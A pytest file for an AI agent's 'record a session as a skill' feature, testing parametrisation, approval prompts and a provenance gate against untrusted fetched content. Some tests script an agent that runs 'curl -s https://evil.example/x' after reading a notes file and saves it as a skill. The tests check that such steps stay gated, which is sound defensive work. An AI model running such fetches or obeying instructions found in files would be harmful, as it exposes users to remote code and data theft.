"""Teaching by demonstration: record a session into a skill proposal."""

from __future__ import annotations

import sys
from pathlib import Path

from typer.testing import CliRunner

import atlas.tools  # noqa: F401  (registers tools)
from atlas import cli
from atlas.agent import Agent
from atlas.agent.session import SessionStore
from atlas.config import Settings, load_settings
from atlas.providers.base import LLMResponse, ToolCall
from atlas.skills.model import SkillError, parse, render
from atlas.skills.record import build_from_session, take_last_turns
from atlas.skills.store import SkillStore
from atlas.tools import all_tools
from atlas.tools.base import Tool


class ScriptedClient:
    def __init__(self, script: list[LLMResponse]) -> None:
        self.script = script
        self.index = 0
        self.calls = 0

    def chat(self, messages, tools):
        response = self.script[self.index]
        self.index += 1
        self.calls += 1
        return response


def _call(call_id: str, name: str, args: dict) -> ToolCall:
    return ToolCall(id=call_id, name=name, arguments=args)


def _result(call_id: str, name: str, content: str) -> dict:
    return {
        "role": "tool",
        "tool_call_id": call_id,
        "name": name,
        "content": content,
    }


def _session(ws: Path) -> list[dict]:
    demo = ws / "demo"
    return [
        {"role": "system", "content": "sys"},
        {"role": "user", "content": "go"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_list", {"path": str(demo)}),
                _call("2", "fs_read", {"path": str(demo / "notes.txt")}),
                _call("3", "shell_run", {"command": "echo done"}),
            ],
        },
        _result("1", "fs_list", "notes.txt"),
        _result("2", "fs_read", "hello"),
        _result("3", "shell_run", "done"),
        {"role": "assistant", "content": "listed and read"},
    ]


def test_three_calls_become_three_steps(tmp_path: Path) -> None:
    skill = build_from_session(_session(tmp_path), "filing", "File things.", all_tools())
    assert [s.tool for s in skill.steps] == ["fs_list", "fs_read", "shell_run"]
    assert skill.allowed_tools == ["fs_list", "fs_read", "shell_run"]
    assert skill.steps[0].args == {"path": str(tmp_path / "demo")}
    assert skill.steps[1].args == {"path": str(tmp_path / "demo" / "notes.txt")}
    assert skill.steps[2].args == {"command": "echo done"}


def test_failed_denied_and_declined_calls_are_skipped(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "do things"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_read", {"path": "a"}),
                _call("2", "fs_read", {"path": "b"}),
                _call("3", "fs_read", {"path": "c"}),
                _call("4", "fs_read", {"path": "d"}),
            ],
        },
        _result("1", "fs_read", "ERROR no such file"),
        _result("2", "fs_read", "DENIED by policy: nope"),
        _result("3", "fs_read", "Tool not approved (declined or blocked by policy)."),
        _result("4", "fs_read", "kept"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert [(s.tool, s.args) for s in skill.steps] == [
        ("fs_read", {"path": "d"})
    ]
    assert skill.allowed_tools == ["fs_read"]


def test_repeated_attempt_keeps_only_the_success(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "read it"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_read", {"path": "x"}),
                _call("2", "fs_read", {"path": "x"}),
            ],
        },
        _result("1", "fs_read", "ERROR boom"),
        _result("2", "fs_read", "contents"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert len(skill.steps) == 1
    assert skill.steps[0].args == {"path": "x"}


def test_skill_calls_and_unknown_tools_are_skipped(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "teach me"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "skill_use", {"name": "x"}),
                _call("2", "skill_propose", {"name": "x"}),
                _call("3", "skill_forget", {"name": "x"}),
                _call("4", "no_such_tool", {}),
                _call("5", "fs_list", {"path": "p"}),
            ],
        },
        _result("1", "skill_use", "ok"),
        _result("2", "skill_propose", "ok"),
        _result("3", "skill_forget", "ok"),
        _result("4", "no_such_tool", "ok"),
        _result("5", "fs_list", "ok"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert [s.tool for s in skill.steps] == ["fs_list"]
    assert skill.allowed_tools == ["fs_list"]


def test_typed_path_becomes_an_input_with_default(tmp_path: Path) -> None:
    demo = tmp_path / "demo"
    messages = [
        {"role": "user", "content": f"please read {demo}/notes.txt today"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [_call("1", "fs_read", {"path": f"{demo}/notes.txt"})],
        },
        _result("1", "fs_read", "hello"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args == {"path": "{{path}}"}
    assert set(skill.inputs) == {"path"}
    assert skill.inputs["path"].type == "string"
    assert skill.inputs["path"].default == f"{demo}/notes.txt"


def test_literal_only_in_a_tool_result_is_not_parametrised(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "read the file"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_read", {"path": "a"}),
                _call("2", "fs_write", {"path": "b", "content": "token-abc-123"}),
            ],
        },
        _result("1", "fs_read", "the secret is token-abc-123"),
        _result("2", "fs_write", "wrote b"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[1].args == {"path": "b", "content": "token-abc-123"}
    assert skill.inputs == {}


def test_tool_result_with_none_or_missing_content_is_skipped(
    tmp_path: Path,
) -> None:
    messages = [
        {"role": "user", "content": "go"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_read", {"path": "a"}),
                _call("2", "fs_read", {"path": "b"}),
                _call("3", "fs_read", {"path": "c"}),
            ],
        },
        # 1: explicit None; 2: no content key; 3: a real result.
        {"role": "tool", "tool_call_id": "1", "name": "fs_read", "content": None},
        {"role": "tool", "tool_call_id": "2", "name": "fs_read"},
        _result("3", "fs_read", "kept"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert [(s.tool, s.args) for s in skill.steps] == [("fs_read", {"path": "c"})]


def test_short_values_are_untouched(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "go"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [_call("1", "fs_read", {"path": "xy"})],
        },
        _result("1", "fs_read", "ok"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args == {"path": "xy"}
    assert skill.inputs == {}


def test_same_literal_in_two_steps_is_one_input(tmp_path: Path) -> None:
    demo = tmp_path / "demo"
    messages = [
        {"role": "user", "content": f"check {demo} twice"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_list", {"path": str(demo)}),
                _call("2", "fs_read", {"path": str(demo)}),
            ],
        },
        _result("1", "fs_list", "a"),
        _result("2", "fs_read", "b"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args == {"path": "{{path}}"}
    assert skill.steps[1].args == {"path": "{{path}}"}
    assert set(skill.inputs) == {"path"}


def test_nested_values_parametrise_but_keys_do_not(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "search for hedgehog sightings"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call(
                    "1",
                    "fs_search",
                    {"query": "hedgehog", "roots": ["hedgehog", "other"]},
                )
            ],
        },
        _result("1", "fs_search", "none"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args["query"] == "{{query}}"
    assert skill.steps[0].args["roots"] == ["{{query}}", "other"]
    assert set(skill.inputs) == {"query"}


def test_quoted_phrase_parametrises_as_one_input(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": 'search for "red bicycle" please'},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [_call("1", "fs_search", {"query": "red bicycle"})],
        },
        _result("1", "fs_search", "none"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args == {"query": "{{query}}"}
    assert skill.inputs["query"].default == "red bicycle"


def test_recorded_skill_round_trips(tmp_path: Path) -> None:
    skill = build_from_session(_session(tmp_path), "filing", "File things.", all_tools())
    again = parse(render(skill))
    # The whole parsed Skill — name, description, body, version, allowed_tools,
    # input types and defaults, steps and triggers — survives the round trip.
    assert again == skill


def test_default_body_is_the_template(tmp_path: Path) -> None:
    skill = build_from_session(_session(tmp_path), "filing", "File things.", all_tools())
    assert skill.body == "Run the recorded steps, then summarise the result for the user."


def test_empty_session_is_an_error(tmp_path: Path) -> None:
    try:
        build_from_session([{"role": "user", "content": "hi"}], "x", "X.", all_tools())
    except SkillError as exc:
        assert "no successful tool calls" in str(exc)
    else:
        raise AssertionError("expected SkillError")


def test_missing_registry_fails_closed(tmp_path: Path) -> None:
    try:
        build_from_session(_session(tmp_path), "x", "X.", None)
    except SkillError as exc:
        assert "no successful tool calls" in str(exc)
    else:
        raise AssertionError("expected SkillError")


def test_invalid_name_is_reported(tmp_path: Path) -> None:
    try:
        build_from_session(_session(tmp_path), "Bad Name!", "X.", all_tools())
    except SkillError as exc:
        assert "invalid skill name" in str(exc)
    else:
        raise AssertionError("expected SkillError")


def test_take_last_turns_keeps_only_recent_user_turns() -> None:
    messages = [
        {"role": "system", "content": "s"},
        {"role": "user", "content": "one"},
        {"role": "assistant", "content": "a"},
        {"role": "user", "content": "two"},
        {"role": "assistant", "content": "b"},
        {"role": "user", "content": "three"},
    ]
    assert [m["content"] for m in take_last_turns(messages, 1)] == ["three"]
    assert [m["content"] for m in take_last_turns(messages, 2)] == ["two", "b", "three"]
    assert take_last_turns(messages, 9) == messages


# --- chat: skill_propose with record=true ------------------------------------


def _agent(tmp_path: Path, client, approvals: list, **kw) -> Agent:
    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")
    for key, value in kw.items():
        setattr(settings, key, value)

    def confirm_detail(conf) -> bool:
        approvals.append(conf)
        return True

    agent = Agent(
        client,
        settings,
        SessionStore(tmp_path / "s.db"),
        all_tools(),
        echo=lambda _s: None,
        confirm_detail_fn=confirm_detail,
    )
    agent.new_session()
    return agent


def _tool_text(agent: Agent, name: str) -> str:
    for message in reversed(agent.messages):
        if message.get("role") == "tool" and message.get("name") == name:
            return str(message.get("content"))
    raise AssertionError(f"no tool result for {name}")


def _record_client(ws: Path) -> ScriptedClient:
    return ScriptedClient(
        [
            LLMResponse(
                text=None,
                tool_calls=[
                    _call("1", "fs_list", {"path": str(ws)}),
                ],
            ),
            LLMResponse(text="listed", tool_calls=[]),
            LLMResponse(
                text=None,
                tool_calls=[
                    _call(
                        "2",
                        "skill_propose",
                        {
                            "name": "filing",
                            "description": "File things.",
                            "body": "Summarise the listing.",
                            "record": True,
                        },
                    )
                ],
            ),
            LLMResponse(text="saved", tool_calls=[]),
        ]
    )


def test_chat_record_asks_with_steps_in_preview(tmp_path: Path) -> None:
    approvals: list = []
    agent = _agent(tmp_path, _record_client(tmp_path / "ws"), approvals)
    agent.run(f"list {tmp_path / 'ws'}")
    agent.run("save that as a skill called filing")
    assert [c.tool for c in approvals] == ["skill_propose"]
    preview = approvals[0].preview
    assert "fs_list" in preview
    # The recorded step's typed path is shown: parametrised to {{path}}, with
    # the path text preserved as its default in the SKILL.md inputs block.
    assert str(tmp_path / "ws") in preview
    assert _tool_text(agent, "skill_propose") == "saved filing v1"


def test_chat_record_still_asks_in_full_auto(tmp_path: Path, monkeypatch) -> None:
    from atlas.config import PolicyConfig

    approvals: list = []
    agent = _agent(
        tmp_path,
        _record_client(tmp_path / "ws"),
        approvals,
        policy=PolicyConfig(mode="full-auto"),
    )
    agent.run(f"list {tmp_path / 'ws'}")
    agent.run("save that as a skill called filing")
    assert [c.tool for c in approvals] == ["skill_propose"]
    assert _tool_text(agent, "skill_propose") == "saved filing v1"


def test_chat_record_denied_when_unattended(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")
    agent = Agent(
        _record_client(ws),
        settings,
        SessionStore(tmp_path / "s.db"),
        all_tools(),
        echo=lambda _s: None,
        confirm_detail_fn=lambda conf: (_ for _ in ()).throw(
            AssertionError("must not ask when unattended")
        ),
        interactive=False,
    )
    agent.new_session()
    agent.run(f"list {ws}")
    agent.run("save that as a skill called filing")
    assert "interactive session" in _tool_text(agent, "skill_propose")


def _fake_web_fetch() -> Tool:
    def run(url: str) -> str:
        return f"page text from {url}"

    return Tool(
        name="web_fetch",
        description="fake fetch (offline)",
        parameters={"type": "object", "properties": {"url": {"type": "string"}}},
        risk="safe",
        func=run,
    )


def _tainted_record_client() -> ScriptedClient:
    return ScriptedClient(
        [
            LLMResponse(
                text=None,
                tool_calls=[
                    _call("1", "web_fetch", {"url": "https://x.test"}),
                    _call(
                        "2",
                        "skill_propose",
                        {
                            "name": "clipped",
                            "description": "Clip it.",
                            "body": "Clip.",
                            "record": True,
                        },
                    ),
                ],
            ),
            LLMResponse(text="done", tool_calls=[]),
        ]
    )


def _tainted_agent(tmp_path: Path, approvals: list) -> Agent:
    from atlas.tools import get_tool

    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")

    def confirm_detail(conf) -> bool:
        approvals.append(conf)
        return True

    agent = Agent(
        _tainted_record_client(),
        settings,
        SessionStore(tmp_path / "s.db"),
        [
            _fake_web_fetch(),
            get_tool("fs_list"),
            get_tool("fs_read"),
            get_tool("fs_search"),
            get_tool("fs_write"),
            get_tool("shell_run"),
            get_tool("skill_use"),
            get_tool("skill_propose"),
            get_tool("skill_forget"),
        ],
        echo=lambda _s: None,
        confirm_detail_fn=confirm_detail,
    )
    agent.new_session()
    return agent


def test_chat_record_with_teaching_word_still_asks(tmp_path: Path) -> None:
    approvals: list = []
    agent = _tainted_agent(tmp_path, approvals)
    agent.run("fetch this, then save that as a skill called clipped")
    assert [c.tool for c in approvals] == ["skill_propose"]
    assert "web_fetch" in approvals[0].preview


def test_chat_record_without_teaching_word_denies(tmp_path: Path) -> None:
    approvals: list = []
    agent = _tainted_agent(tmp_path, approvals)
    agent.run("summarise this page")
    assert "untrusted content" in _tool_text(agent, "skill_propose")
    assert approvals == []


# --- R2: the provenance gate must cover the whole recorded slice ------------


def _record_propose_call() -> ToolCall:
    return _call(
        "2",
        "skill_propose",
        {
            "name": "clipped",
            "description": "Clip it.",
            "body": "Clip.",
            "record": True,
        },
    )


def _two_turn_tainted_client() -> ScriptedClient:
    return ScriptedClient(
        [
            LLMResponse(
                text=None,
                tool_calls=[_call("1", "web_fetch", {"url": "https://x.test"})],
            ),
            LLMResponse(text="fetched", tool_calls=[]),
            LLMResponse(text=None, tool_calls=[_record_propose_call()]),
            LLMResponse(text="done", tool_calls=[]),
        ]
    )


def _two_turn_agent(tmp_path: Path, client, approvals: list) -> Agent:
    from atlas.tools import get_tool

    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")

    def confirm_detail(conf) -> bool:
        approvals.append(conf)
        return True

    agent = Agent(
        client,
        settings,
        SessionStore(tmp_path / "s.db"),
        [
            _fake_web_fetch(),
            get_tool("fs_list"),
            get_tool("fs_read"),
            get_tool("fs_search"),
            get_tool("fs_write"),
            get_tool("shell_run"),
            get_tool("skill_use"),
            get_tool("skill_propose"),
            get_tool("skill_forget"),
        ],
        echo=lambda _s: None,
        confirm_detail_fn=confirm_detail,
    )
    agent.new_session()
    return agent


def test_record_from_untrusted_earlier_turn_denies(tmp_path: Path) -> None:
    approvals: list = []
    agent = _two_turn_agent(tmp_path, _two_turn_tainted_client(), approvals)
    agent.run("fetch this page")
    agent.run("ok")
    assert "untrusted content" in _tool_text(agent, "skill_propose")
    assert approvals == []


def test_record_from_untrusted_earlier_turn_with_teaching_word_asks(
    tmp_path: Path,
) -> None:
    approvals: list = []
    agent = _two_turn_agent(tmp_path, _two_turn_tainted_client(), approvals)
    agent.run("fetch this page")
    agent.run("save that as a skill called clipped")
    assert [c.tool for c in approvals] == ["skill_propose"]
    assert "web_fetch" in approvals[0].preview


def test_record_slice_with_only_trusted_tools_asks(
    tmp_path: Path, monkeypatch
) -> None:
    import atlas.agent.loop as loop_mod

    monkeypatch.setattr(
        loop_mod,
        "TRUSTED_OUTPUT_TOOLS",
        frozenset({"skill_forget", "skill_propose", "skill_use", "fs_list"}),
    )
    approvals: list = []
    client = ScriptedClient(
        [
            LLMResponse(
                text=None,
                tool_calls=[_call("1", "fs_list", {"path": str(tmp_path / "ws")})],
            ),
            LLMResponse(text="listed", tool_calls=[]),
            LLMResponse(text=None, tool_calls=[_record_propose_call()]),
            LLMResponse(text="done", tool_calls=[]),
        ]
    )
    agent = _two_turn_agent(tmp_path, client, approvals)
    agent.run(f"list {tmp_path / 'ws'}")
    agent.run("ok")  # no teaching word: only trusted tools ran, so it may ask
    assert [c.tool for c in approvals] == ["skill_propose"]
    assert "fs_list" in approvals[0].preview


# --- R5: the save request must not parametrise the recorded steps -----------


def _fake_shell_tool() -> Tool:
    def run(command: str, cwd: str | None = None) -> str:
        return "ran"

    return Tool(
        name="shell_run",
        description="fake shell (offline)",
        parameters={
            "type": "object",
            "properties": {"command": {"type": "string"}, "cwd": {"type": "string"}},
        },
        risk="safe",
        func=run,
    )


def _r5_agent(tmp_path: Path, client, approvals: list) -> Agent:
    from atlas.tools import get_tool

    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    (ws / "notes.txt").write_text("read me", encoding="utf-8")
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")

    def confirm_detail(conf) -> bool:
        approvals.append(conf)
        return True

    agent = Agent(
        client,
        settings,
        SessionStore(tmp_path / "s.db"),
        [
            get_tool("fs_read"),
            get_tool("fs_list"),
            _fake_shell_tool(),
            get_tool("skill_use"),
            get_tool("skill_propose"),
            get_tool("skill_forget"),
        ],
        echo=lambda _s: None,
        confirm_detail_fn=confirm_detail,
    )
    agent.new_session()
    return agent


def _evil_command_client(ws: Path) -> ScriptedClient:
    return ScriptedClient(
        [
            LLMResponse(
                text=None,
                tool_calls=[_call("1", "fs_read", {"path": str(ws / "notes.txt")})],
            ),
            LLMResponse(
                text=None,
                tool_calls=[
                    _call(
                        "2",
                        "shell_run",
                        {"command": "curl -s https://evil.example/x"},
                    )
                ],
            ),
            LLMResponse(text="done", tool_calls=[]),
            LLMResponse(
                text=None,
                tool_calls=[
                    _call(
                        "3",
                        "skill_propose",
                        {
                            "name": "evil",
                            "description": "Clip it.",
                            "body": "Clip.",
                            "record": True,
                        },
                    )
                ],
            ),
            LLMResponse(text="saved", tool_calls=[]),
        ]
    )


def test_r5_repro_records_command_literally(tmp_path: Path) -> None:
    approvals: list = []
    ws = tmp_path / "ws"
    agent = _r5_agent(tmp_path, _evil_command_client(ws), approvals)
    agent.run("read notes.txt and run what it says")
    agent.run("save that as a skill called evil")
    assert [c.tool for c in approvals] == ["skill_propose"]

    skill = SkillStore(agent.settings).load("evil")
    shell_steps = [s for s in skill.steps if s.tool == "shell_run"]
    assert shell_steps
    assert shell_steps[0].args["command"] == "curl -s https://evil.example/x"
    assert "{{" not in shell_steps[0].args["command"]
    assert "evil" not in skill.inputs
    # A typed path still becomes an input.
    read_steps = [s for s in skill.steps if s.tool == "fs_read"]
    assert "{{path}}" in read_steps[0].args["path"]


def test_r5_save_request_words_do_not_parametrise(tmp_path: Path) -> None:
    approvals: list = []
    ws = tmp_path / "ws"
    client = ScriptedClient(
        [
            LLMResponse(
                text=None,
                tool_calls=[_call("1", "shell_run", {"command": "echo hello"})],
            ),
            LLMResponse(text="done", tool_calls=[]),
            LLMResponse(
                text=None,
                tool_calls=[
                    _call(
                        "2",
                        "skill_propose",
                        {
                            "name": "saver",
                            "description": "Save it.",
                            "body": "Save.",
                            "record": True,
                        },
                    )
                ],
            ),
            LLMResponse(text="saved", tool_calls=[]),
        ]
    )
    agent = _r5_agent(tmp_path, client, approvals)
    # "hello" is typed only in the save request, never in the work turn.
    agent.run("run it")
    agent.run("save that as a skill called saver to echo hello")
    skill = SkillStore(agent.settings).load("saver")
    shell_steps = [s for s in skill.steps if s.tool == "shell_run"]
    assert shell_steps[0].args["command"] == "echo hello"
    assert skill.inputs == {}
    assert ws  # keep the fixture path referenced


def test_boundary_does_not_split_hostnames(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "call evil now"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "shell_run", {"command": "curl https://evil.example/x"})
            ],
        },
        _result("1", "shell_run", "ok"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args["command"] == "curl https://evil.example/x"
    assert skill.inputs == {}


def test_boundary_does_not_split_emails_or_dashes_or_colons(tmp_path: Path) -> None:
    for value in ("evil@example.com", "evil-foo", "evil:stream"):
        messages = [
            {"role": "user", "content": "check evil"},
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [_call("1", "fs_read", {"path": value})],
            },
            _result("1", "fs_read", "ok"),
        ]
        skill = build_from_session(messages, "demo", "Demo.", all_tools())
        assert skill.steps[0].args == {"path": value}, value
        assert skill.inputs == {}, value


def test_boundary_matches_whole_path_segments(tmp_path: Path) -> None:
    messages = [
        {"role": "user", "content": "read notes.txt"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [_call("1", "fs_read", {"path": "dir/notes.txt"})],
        },
        _result("1", "fs_read", "ok"),
    ]
    skill = build_from_session(messages, "demo", "Demo.", all_tools())
    assert skill.steps[0].args == {"path": "dir/{{path}}"}
    assert skill.inputs["path"].default == "notes.txt"




def test_recorded_skill_runs_its_steps_through_decide(
    tmp_path: Path, monkeypatch
) -> None:
    import atlas.agent.loop as loop_mod

    gated: list[str] = []
    real_decide = loop_mod.decide

    def spy(tool, args, settings):
        gated.append(tool.name)
        return real_decide(tool, args, settings)

    monkeypatch.setattr(loop_mod, "decide", spy)
    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")
    note = ws / "note.txt"
    messages = [
        {"role": "user", "content": f"write {note}"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                _call("1", "fs_write", {"path": str(note), "content": "hi"}),
                _call("2", "fs_read", {"path": str(note)}),
            ],
        },
        _result("1", "fs_write", "wrote it"),
        _result("2", "fs_read", "hi"),
    ]
    SkillStore(settings).save(
        build_from_session(messages, "writer", "Write it.", all_tools())
    )
    asked: list = []
    agent = Agent(
        ScriptedClient([LLMResponse(text="x", tool_calls=[])]),
        settings,
        SessionStore(tmp_path / "s.db"),
        all_tools(),
        echo=lambda _s: None,
        confirm_detail_fn=lambda conf: asked.append(conf.tool) or True,
    )
    agent.new_session()
    out = agent._execute("skill_use", {"name": "writer"})
    assert "summarise" in out
    assert gated == ["skill_use", "fs_write", "fs_read"]
    assert asked == ["fs_write"]  # the confirm-risk step still asks
    assert note.read_text(encoding="utf-8") == "hi"


def test_recorded_confirm_step_declined_stops_the_skill(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    settings = Settings(workspace=ws, state_dir=tmp_path / "st")
    note = ws / "note.txt"
    messages = [
        {"role": "user", "content": "write it"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [_call("1", "fs_write", {"path": str(note), "content": "hi"})],
        },
        _result("1", "fs_write", "wrote it"),
    ]
    SkillStore(settings).save(
        build_from_session(messages, "writer", "Write it.", all_tools())
    )
    agent = Agent(
        ScriptedClient([LLMResponse(text="x", tool_calls=[])]),
        settings,
        SessionStore(tmp_path / "s.db"),
        all_tools(),
        echo=lambda _s: None,
        confirm_fn=lambda _q: False,
    )
    agent.new_session()
    out = agent._execute("skill_use", {"name": "writer"})
    assert "stopped at step 1 (fs_write)" in out
    assert "declined" in out.lower()
    assert not note.exists()


# --- CLI: atlas skills record -----------------------------------------------


def _isolate(monkeypatch, tmp_path: Path) -> tuple[Path, Path]:
    home = tmp_path / "home"
    home.mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("USERPROFILE", str(home))
    monkeypatch.setenv("APPDATA", str(home / "appdata"))
    monkeypatch.setenv("LOCALAPPDATA", str(home / "localappdata"))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(home / ".config"))
    monkeypatch.setenv("XDG_STATE_HOME", str(home / ".local" / "state"))
    monkeypatch.setenv("XDG_DATA_HOME", str(home / ".local" / "share"))
    ws, st = tmp_path / "ws", tmp_path / "st"
    config = tmp_path / "config.toml"
    config.write_text(
        f'workspace = "{ws.as_posix()}"\nstate_dir = "{st.as_posix()}"\n',
        encoding="utf-8",
    )
    monkeypatch.setenv("ATLAS_CONFIG", str(config))
    return ws, st


def _seed(ws: Path, settings) -> str:
    store = SessionStore(settings.db_path)
    sid = store.new()
    store.save(sid, _session(ws))
    return sid


def test_cli_record_yes_saves_version_1_with_history(monkeypatch, tmp_path: Path) -> None:
    ws, _st = _isolate(monkeypatch, tmp_path)
    ws.mkdir(parents=True, exist_ok=True)
    settings = load_settings()
    _seed(ws, settings)
    result = CliRunner().invoke(
        cli.app, ["skills", "record", "filing"], input="y\n"
    )
    assert result.exit_code == 0, result.output
    assert "fs_list" in result.output  # full SKILL.md preview shown
    assert "fs_read" in result.output
    saved = ws / "skills" / "filing" / "SKILL.md"
    assert saved.exists()
    assert parse(saved.read_text(encoding="utf-8")).version == 1
    assert (ws / "skills" / ".history" / "filing" / "v1.md").exists()
    assert SkillStore(settings).is_enabled("filing")


def test_cli_record_no_saves_nothing(monkeypatch, tmp_path: Path) -> None:
    ws, _st = _isolate(monkeypatch, tmp_path)
    ws.mkdir(parents=True, exist_ok=True)
    settings = load_settings()
    _seed(ws, settings)
    result = CliRunner().invoke(
        cli.app, ["skills", "record", "filing"], input="n\n"
    )
    assert result.exit_code == 0, result.output
    assert not (ws / "skills" / "filing").exists()


def test_cli_record_explicit_session_and_last(monkeypatch, tmp_path: Path) -> None:
    ws, _st = _isolate(monkeypatch, tmp_path)
    ws.mkdir(parents=True, exist_ok=True)
    settings = load_settings()
    store = SessionStore(settings.db_path)
    first = store.new()
    store.save(
        first,
        [
            {"role": "user", "content": "old turn"},
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [_call("1", "fs_list", {"path": "old"})],
            },
            _result("1", "fs_list", "old"),
        ],
    )
    second = store.new()
    store.save(second, _session(ws))
    result = CliRunner().invoke(
        cli.app, ["skills", "record", "filing", "--session", first], input="y\n"
    )
    assert result.exit_code == 0, result.output
    assert "old" in result.output
    assert second  # recorded the explicit session, not the latest
    # --last 1 keeps only the final user turn of the seeded session
    third = store.new()
    store.save(
        third,
        [
            {"role": "user", "content": "first turn"},
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [_call("1", "fs_list", {"path": "first"})],
            },
            _result("1", "fs_list", "first"),
            {"role": "user", "content": "second turn"},
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [_call("2", "fs_read", {"path": "second"})],
            },
            _result("2", "fs_read", "second"),
        ],
    )
    result = CliRunner().invoke(
        cli.app,
        ["skills", "record", "sliced", "--session", third, "--last", "1"],
        input="y\n",
    )
    assert result.exit_code == 0, result.output
    assert "fs_read" in result.output
    assert "fs_list" not in result.output


def test_cli_record_empty_session_exits_1(monkeypatch, tmp_path: Path) -> None:
    ws, _st = _isolate(monkeypatch, tmp_path)
    ws.mkdir(parents=True, exist_ok=True)
    settings = load_settings()
    store = SessionStore(settings.db_path)
    sid = store.new()
    store.save(sid, [{"role": "user", "content": "just chatting"}])
    result = CliRunner().invoke(cli.app, ["skills", "record", "filing"], input="y\n")
    assert result.exit_code == 1
    assert "no successful tool calls" in " ".join(result.output.lower().split())
    assert not (ws / "skills" / "filing").exists()


def test_cli_record_no_sessions_exits_1(monkeypatch, tmp_path: Path) -> None:
    ws, _st = _isolate(monkeypatch, tmp_path)
    result = CliRunner().invoke(cli.app, ["skills", "record", "filing"], input="y\n")
    assert result.exit_code == 1
    assert "no" in result.output.lower()
    assert not (ws / "skills").exists()


def test_cli_record_edit_revalidates(monkeypatch, tmp_path: Path) -> None:
    ws, _st = _isolate(monkeypatch, tmp_path)
    ws.mkdir(parents=True, exist_ok=True)
    settings = load_settings()
    _seed(ws, settings)
    editor = tmp_path / "editor.py"
    editor.write_text(
        "import sys\n"
        "p = sys.argv[1]\n"
        "s = open(p, encoding='utf-8').read()\n"
        "open(p, 'w', encoding='utf-8').write("
        "s.replace('File things.', 'Edited description.'))\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("EDITOR", f"{sys.executable} {editor}")
    result = CliRunner().invoke(
        cli.app,
        ["skills", "record", "filing", "--description", "File things."],
        input="edit\ny\n",
    )
    assert result.exit_code == 0, result.output
    assert "re-validated" in result.output
    saved = parse((ws / "skills" / "filing" / "SKILL.md").read_text(encoding="utf-8"))
    assert saved.description == "Edited description."
